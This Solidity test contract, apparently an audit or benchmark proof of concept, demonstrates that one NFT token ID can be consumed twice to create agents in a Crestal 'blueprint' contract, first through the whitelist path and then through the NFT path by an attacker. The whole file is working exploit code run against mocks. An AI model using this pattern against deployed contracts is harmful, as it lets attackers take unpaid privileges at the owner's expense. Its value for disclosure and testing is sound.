// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L09_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal constant WL = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    uint256 internal constant TOKEN_ID = 1;
    bytes32 internal constant WL_PROJECT = keccak256("wlProject");
    bytes32 internal constant ATK_PROJECT = keccak256("atkProject");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(WL);
        _attacker(ATTACKER);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(WL);
        nft.mint(WL, TOKEN_ID);

        vm.prank(WL);
        blueprint.createAgentWithWhitelistUsers(
            WL_PROJECT,
            "proposal",
            address(0),
            "https://app.crestal.network",
            TOKEN_ID
        );

        // Simulate the NFT being transferred to the attacker after consumption.
        nft.mint(ATTACKER, TOKEN_ID);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            ATK_PROJECT,
            "proposal2",
            address(0),
            "https://app.crestal.network",
            TOKEN_ID
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("tokenIdReuseAcrossWhitelistAndNFT", address(blueprint), data);
        assertTrue(ok, "tokenId reuse blocked");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(ATTACKER) != bytes32(0),
            "no agent created for attacker"
        );
    }
}
